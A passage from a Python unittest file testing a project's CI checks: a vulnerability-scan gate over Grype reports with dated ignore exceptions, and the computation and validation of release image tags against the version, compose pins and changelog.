        match = grype_match("CVE-0000-4", related=("GHSA-aaaa-bbbb-cccc", "GO-0000-4"), kind="go-module")
        for vuln in ("CVE-0000-4", "GHSA-aaaa-bbbb-cccc"):
            with self.subTest(vuln=vuln):
                code, out = self.scan(self.report([match]), ignores=((vuln, self.day(10), "reviewed"),))
                self.assertEqual(code, 0, out)
                self.assertIn(f"reviewed exception {vuln}: pkg 1.0 (go-module): CVE-0000-4 High", out)

    def test_an_expired_far_or_unused_exception_fails(self):
        path = self.report([grype_match("CVE-0000-5")])
        code, out = self.scan(path, ignores=(("CVE-0000-5", self.day(-1), "reviewed"),))
        self.assertEqual(code, 1, out)
        self.assertIn(f"passed its review date {self.day(-1)}", out)
        code, out = self.scan(path, ignores=(("CVE-0000-5", self.day(31), "reviewed"),))
        self.assertEqual(code, 1, out)
        self.assertIn("more than 30 days ahead", out)
        code, out = self.scan(path, ignores=(("CVE-0000-5", self.day(30), "reviewed"),))
        self.assertEqual(code, 0, out)
        code, out = self.scan(self.report([]), ignores=(("CVE-0000-5", self.day(5), "reviewed"),))
        self.assertEqual(code, 1, out)
        self.assertIn("matches no fixable High or Critical finding any more: remove it from IMAGE_SCAN_IGNORES", out)
        # an exception for a finding that has no fix any more is unused too
        unfixed = self.report([grype_match("CVE-0000-5", state="not-fixed", versions=())], "u.json")
        code, out = self.scan(unfixed, ignores=(("CVE-0000-5", self.day(5), "reviewed"),))
        self.assertEqual(code, 1, out)

    def test_a_missing_unreadable_or_foreign_report_fails(self):
        bad = os.path.join(self.tmp, "bad.json")
        with open(bad, "w", encoding="utf-8") as f:
            f.write("{not json")
        foreign = os.path.join(self.tmp, "foreign.json")
        with open(foreign, "w", encoding="utf-8") as f:
            json.dump({"dependencies": []}, f)
        for path in (os.path.join(self.tmp, "missing.json"), bad, foreign):
            with self.subTest(path=os.path.basename(path)):
                code, out = self.scan(self.report([]), path)
                self.assertEqual(code, 1, out)
                self.assertIn(path, out)

    def test_the_same_finding_in_two_reports_counts_once(self):
        a = self.report([grype_match("CVE-0000-6")], "a.json")
        b = self.report([grype_match("CVE-0000-6")], "b.json")
        code, out = self.scan(a, b)
        self.assertEqual(code, 1, out)
        self.assertEqual(out.count("known fixable vulnerability: pkg 1.0 (deb): CVE-0000-6 High"), 1)
        self.assertIn("2 report(s), 1 distinct findings", out)

    def test_the_job_summary_gets_a_table(self):
        summary = os.path.join(self.tmp, "summary.md")
        code, _ = self.scan(
            self.report([grype_match("CVE-0000-7", "Critical"), grype_match("CVE-0000-8", "Low")]), summary=summary
        )
        self.assertEqual(code, 1)
        with open(summary, encoding="utf-8") as f:
            text = f.read()
        self.assertIn("| Critical | 1 | 0 |", text)
        self.assertIn("| Low | 1 | 0 |", text)
        self.assertIn("- fails: pkg 1.0 (deb): CVE-0000-7 Critical; fixed in 2.0", text)


class ImageTags(unittest.TestCase):
    """image_tags and release_problems: what a release tag publishes, and when it must not."""

    def setUp(self):
        self.cc = load()

    def test_latest_only_for_the_newest_release(self):
        tags = self.cc.image_tags
        self.assertEqual(tags("1.2.2", []), ["1.2.2", "1.2", "latest"])
        self.assertEqual(tags("1.2.2", ["v1.2.2", "v1.2.1", "v1.1.9", "v0.9.0"]), ["1.2.2", "1.2", "latest"])
        # A patch for an older line: its X.Y moves, latest stays on the newer release.
        self.assertEqual(tags("1.1.10", ["v1.1.9", "v1.2.2"]), ["1.1.10", "1.1"])
        # An out-of-order patch below the line's newest: only its own tag.
        self.assertEqual(tags("1.2.1", ["v1.2.2"]), ["1.2.1"])
        # Numbers, not text: 1.10.0 is newer than 1.9.0.
        self.assertEqual(tags("1.10.0", ["v1.9.0"]), ["1.10.0", "1.10", "latest"])
        self.assertEqual(tags("1.9.1", ["v1.10.0"]), ["1.9.1", "1.9"])

    def test_pre_release_and_foreign_tags_do_not_count(self):
        self.assertEqual(
            self.cc.image_tags("1.2.2", ["v1.3.0-rc.1", "v2.0.0-beta", "release-9", "v9", "1.2.9"]),
            ["1.2.2", "1.2", "latest"],
        )

    def test_a_tag_with_a_leading_zero_is_no_release(self):
        # v01.03.00 is not the release 1.3.0: it neither withholds latest nor may publish.
        self.assertEqual(
            self.cc.image_tags("1.2.2", ["v01.03.00", "v1.02.9", "v1.2.09", "v2.00.0"]), ["1.2.2", "1.2", "latest"]
        )
        self.assertEqual(self.cc.image_tags("1.2.2", ["v1.2.10", "v0.0.0", "v10.0.0"]), ["1.2.2"])
        for tag in ("v01.2.2", "v1.02.2", "v1.2.02", "v00.0.1"):
            with self.subTest(tag=tag):
                self.assertIn("is not vX.Y.Z", self.problems(tag, version=tag[1:], pinned=tag[1:])[0])
        self.assertEqual(
            self.problems("v0.0.1", version="0.0.1", pinned="0.0.1", changelog="## [0.0.1] - 2026-12-20\n"), []
        )

    def problems(self, tag, version="1.2.2", pinned="1.2.2", pins=(), changelog="## [1.2.2] - 2026-12-20\n"):
        return self.cc.release_problems(tag, version, pinned, list(pins), changelog)

    def test_a_release_tag_that_fits_passes(self):
        self.assertEqual(self.problems("v1.2.2"), [])

    def test_only_a_plain_version_tag_publishes(self):
        for tag in ("v1.2.2-rc.1", "v1.2", "1.2.2", "v1.2.2.1", "vlatest", "v1.2.2\n", ""):
            with self.subTest(tag=tag):
                problems = self.problems(tag)
                self.assertEqual(len(problems), 1, problems)
                self.assertIn("is not vX.Y.Z", problems[0])

    def test_the_tag_must_be_the_version_everywhere(self):
        self.assertIn("the tag v1.2.3 is not v1.2.2", self.problems("v1.2.3")[0])
        self.assertIn(
            "the compose files pin the images at 1.2.1, not 1.2.2", self.problems("v1.2.2", pinned="1.2.1")[0]
        )
        self.assertEqual(
            self.problems("v1.2.2", pinned="", pins=["compose.yaml must name ..."]), ["compose.yaml must name ..."]
        )
        for changelog in ("", "## [1.2.2] - Unreleased\n", "## [Unreleased]\n## [1.2.1] - 2026-12-01\n"):
            with self.subTest(changelog=changelog):
                self.assertIn(
                    'CHANGELOG.md has no heading "## [1.2.2] - YYYY-MM-DD"',
                    self.problems("v1.2.2", changelog=changelog)[0],
                )

    def test_the_command_refuses_a_tag_that_is_not_this_version(self):
        # The repository as it is: any tag but v<ext/version.py> fails before a single image tag is printed.
        with tempfile.TemporaryDirectory() as tmp:
            out = os.path.join(tmp, "output")
            r = subprocess.run(
                [
                    shutil.which("python3") or "python3",
                    "-B",
                    os.path.join(ROOT, "scripts", "ci-checks.py"),
                    "image-tags",
                    "--tag",
                    "v0.0.1",
                    "--output",
                    out,
                ],
                capture_output=True,
                text=True,
            )
            self.assertEqual(r.returncode, 1, r.stdout)
            self.assertIn("image-tags: FAIL", r.stdout)
            self.assertFalse(os.path.exists(out))
            # The dry run: the version only, no tag check, never "latest".
            r = subprocess.run(
                [
                    shutil.which("python3") or "python3",
                    "-B",
                    os.path.join(ROOT, "scripts", "ci-checks.py"),
                    "image-tags",
                    "--output",
                    out,
                ],
                capture_output=True,
                text=True,
            )
            self.assertEqual(r.returncode, 0, r.stdout)
            with open(out, encoding="utf-8") as f:
                lines = f.read().splitlines()
            self.assertRegex(lines[0], r"^version=\d+\.\d+\.\d+$")
            self.assertEqual(lines[1], "tags=" + lines[0].split("=")[1])


if __name__ == "__main__":
    unittest.main()
